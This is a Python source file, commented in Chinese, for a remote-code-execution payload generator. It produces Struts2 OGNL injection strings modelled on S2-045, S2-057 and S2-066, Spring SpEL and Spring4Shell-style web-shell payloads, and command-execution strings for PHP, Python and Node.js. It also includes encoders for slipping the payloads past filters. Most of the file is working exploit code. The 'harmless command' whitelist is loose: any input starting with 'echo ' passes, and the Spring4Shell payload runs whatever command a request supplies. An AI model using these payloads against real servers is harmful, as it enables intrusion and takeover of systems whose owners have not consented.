"""
RCE Payload Generator
生成各种语言的RCE payload
"""

from typing import List, Dict, Optional
import base64
import urllib.parse


# 无害命令白名单
HARMLESS_COMMANDS = [
    'whoami',
    'pwd',
    'hostname',
    'id',
    'echo',
    'uname',
    'cat /etc/hostname',
    'cat /etc/issue',
]


class RCEPayloadGenerator:
    """RCE Payload生成器"""
    
    def __init__(self):
        self.harmless_commands = HARMLESS_COMMANDS
    
    def validate_command(self, command: str) -> bool:
        """验证命令是否无害"""
        cmd_lower = command.lower().strip()
        
        # 检查是否在白名单中
        for harmless in self.harmless_commands:
            if cmd_lower == harmless.lower():
                return True
            # 允许echo带参数
            if cmd_lower.startswith('echo '):
                return True
        
        return False
    
    def generate_java_rce(self, command: str, framework: str = 'generic') -> List[str]:
        """
        生成Java RCE payload
        
        Args:
            command: 要执行的命令
            framework: 框架类型 (struts2, spring, generic)
        
        Returns:
            Payload列表
        """
        if not self.validate_command(command):
            raise ValueError(f"Command '{command}' is not in harmless whitelist")
        
        payloads = []
        
        if framework == 'struts2':
            # Struts2 OGNL注入
            # S2-045风格
            ognl_payload = (
                "%{(#_='multipart/form-data')."
                "(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)."
                "(#_memberAccess?(#_memberAccess=#dm):((#container=#context['com.opensymphony.xwork2.ActionContext.container'])."
                "(#ognlUtil=#container.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class))."
                "(#ognlUtil.getExcludedPackageNames().clear())."
                "(#ognlUtil.getExcludedClasses().clear())."
                "(#context.setMemberAccess(#dm))))."
                f"(#cmd='{command}')."
                "(#iswin=(@java.lang.System@getProperty('os.name').toLowerCase().contains('win')))."
                "(#cmds=(#iswin?{'cmd.exe','/c',#cmd}:{'/bin/bash','-c',#cmd}))."
                "(#p=new java.lang.ProcessBuilder(#cmds))."
                "(#p.redirectErrorStream(true)).(#process=#p.start())."
                "(#ros=(@org.apache.struts2.ServletActionContext@getResponse().getOutputStream()))."
                "(@org.apache.commons.io.IOUtils@copy(#process.getInputStream(),#ros))."
                "(#ros.flush())}"
            )
            payloads.append(ognl_payload)
            
            # S2-057风格
            ognl_simple = (
                "${(#_memberAccess=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)."
                "(#w=#context.get('com.opensymphony.xwork2.dispatcher.HttpServletResponse').getWriter())."
                f"(#w.print(@org.apache.commons.io.IOUtils@toString(@java.lang.Runtime@getRuntime().exec('{command}').getInputStream())))."
                "(#w.close())}"
            )
            payloads.append(ognl_simple)
            
            # S2-066风格（文件名注入）
            filename_payload = (
                "%{(#request.map=#@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)."
                f"(#cmd='{command}')."
                "(#iswin=(@java.lang.System@getProperty('os.name').toLowerCase().contains('win')))."
                "(#cmds=(#iswin?{'cmd.exe','/c',#cmd}:{'/bin/bash','-c',#cmd}))."
                "(#p=new java.lang.ProcessBuilder(#cmds))."
                "(#p.redirectErrorStream(true))."
                "(#process=#p.start())."
                "(#ros=(@org.apache.struts2.ServletActionContext@getResponse().getOutputStream()))."
                "(@org.apache.commons.io.IOUtils@copy(#process.getInputStream(),#ros))."
                "(#ros.flush())}.txt"
            )
            payloads.append(filename_payload)
        
        elif framework == 'spring':
            # Spring SpEL注入
            spel_payload = (
                "T(java.lang.Runtime).getRuntime().exec('"
                f"{command}"
                "')"
            )
            payloads.append(spel_payload)
            
            # Spring4Shell风格
            spring4shell = (
                "class.module.classLoader.resources.context.parent.pipeline.first.pattern="
                "%{c2}i if(request.getParameter(\"cmd\")!=null){ "
                "java.io.InputStream in = %{c1}java.lang.Runtime@getRuntime().exec(request.getParameter(\"cmd\")).getInputStream(); "
                "int a = -1; byte[] b = new byte[2048]; "
                "while((a=in.read(b))!=-1){ out.println(new String(b)); } "
                "} %{suffix}i"
            )
            payloads.append(spring4shell)
        
        else:
            # 通用Java RCE
            generic_payload = f"Runtime.getRuntime().exec(\"{command}\")"
            payloads.append(generic_payload)
        
        return payloads
    
    def generate_php_rce(self, command: str) -> List[str]:
        """
        生成PHP RCE payload
        
        Args:
            command: 要执行的命令
        
        Returns:
            Payload列表
        """
        if not self.validate_command(command):
            raise ValueError(f"Command '{command}' is not in harmless whitelist")
        
        payloads = []
        
        # system()
        payloads.append(f"system('{command}');")
        
        # exec()
        payloads.append(f"echo exec('{command}');")
        
        # shell_exec()
        payloads.append(f"echo shell_exec('{command}');")
        
        # passthru()
        payloads.append(f"passthru('{command}');")
        
        # `反引号`
        payloads.append(f"echo `{command}`;")
        
        # popen()
        payloads.append(
            f"$fp=popen('{command}','r');"
            "while(!feof($fp)){echo fgets($fp);}pclose($fp);"
        )
        
        # proc_open()
        payloads.append(
            f"$proc=proc_open('{command}',array(array('pipe','r'),array('pipe','w'),array('pipe','w')),$pipes);"
            "echo stream_get_contents($pipes[1]);proc_close($proc);"
        )
        
        return payloads
    
    def generate_python_rce(self, command: str) -> List[str]:
        """
        生成Python RCE payload
        
        Args:
            command: 要执行的命令
        
        Returns:
            Payload列表
        """
        if not self.validate_command(command):
            raise ValueError(f"Command '{command}' is not in harmless whitelist")
        
        payloads = []
        
        # os.system()
        payloads.append(f"__import__('os').system('{command}')")
        
        # os.popen()
        payloads.append(f"__import__('os').popen('{command}').read()")
        
        # subprocess.check_output()
        payloads.append(
            f"__import__('subprocess').check_output('{command}',shell=True).decode()"
        )
        
        # subprocess.Popen()
        payloads.append(
            f"__import__('subprocess').Popen('{command}',shell=True,stdout=__import__('subprocess').PIPE).stdout.read().decode()"
        )
        
        # eval()
        payloads.append(
            f"eval(\"__import__('os').popen('{command}').read()\")"
        )
        
        # exec()
        payloads.append(
            f"exec(\"import os;print(os.popen('{command}').read())\")"
        )
        
        return payloads
    
    def generate_nodejs_rce(self, command: str) -> List[str]:
        """
        生成Node.js RCE payload
        
        Args:
            command: 要执行的命令
        
        Returns:
            Payload列表
        """
        if not self.validate_command(command):
            raise ValueError(f"Command '{command}' is not in harmless whitelist")
        
        payloads = []
        
        # child_process.exec()
        payloads.append(
            f"require('child_process').exec('{command}',function(e,s,t){{console.log(s)}})"
        )
        
        # child_process.execSync()
        payloads.append(
            f"require('child_process').execSync('{command}').toString()"
        )
        
        # child_process.spawn()
        payloads.append(
            f"require('child_process').spawn('{command}',{{shell:true}})"
        )
        
        # eval()
        payloads.append(
            f"eval(\"require('child_process').execSync('{command}').toString()\")"
        )
        
        return payloads
    
    def encode_payload(self, payload: str, encoding: str = 'url') -> str:
        """
        编码payload
        
        Args:
            payload: 原始payload
            encoding: 编码类型 (url, base64, hex)
        
        Returns:
            编码后的payload
        """
        if encoding == 'url':
            return urllib.parse.quote(payload)
        elif encoding == 'url_double':
            return urllib.parse.quote(urllib.parse.quote(payload))
        elif encoding == 'base64':
            return base64.b64encode(payload.encode()).decode()
        elif encoding == 'hex':
            return payload.encode().hex()
        else:
            return payload
    
    def generate_all_variants(self, command: str, framework: str = 'generic') -> Dict[str, List[str]]:
        """
        生成所有语言的payload变体
        
        Args:
            command: 要执行的命令
            framework: 框架类型
        
        Returns:
            按语言分类的payload字典
        """
        return {
            'java': self.generate_java_rce(command, framework),
            'php': self.generate_php_rce(command),
            'python': self.generate_python_rce(command),
            'nodejs': self.generate_nodejs_rce(command),
        }


# 测试代码
if __name__ == '__main__':
    generator = RCEPayloadGenerator()
    
    print("=== Java RCE Payloads (Struts2) ===")
    java_payloads = generator.generate_java_rce('whoami', 'struts2')
    for i, payload in enumerate(java_payloads, 1):
        print(f"\n{i}. {payload[:100]}...")
    
    print("\n\n=== PHP RCE Payloads ===")
    php_payloads = generator.generate_php_rce('whoami')
    for i, payload in enumerate(php_payloads, 1):
        print(f"{i}. {payload}")
    
    print("\n\n=== Python RCE Payloads ===")
    python_payloads = generator.generate_python_rce('whoami')
    for i, payload in enumerate(python_payloads, 1):
        print(f"{i}. {payload}")
    
    print("\n\n=== Node.js RCE Payloads ===")
    nodejs_payloads = generator.generate_nodejs_rce('whoami')
    for i, payload in enumerate(nodejs_payloads, 1):
        print(f"{i}. {payload}")
    
    print("\n\n✅ RCE Payload Generator测试完成！")
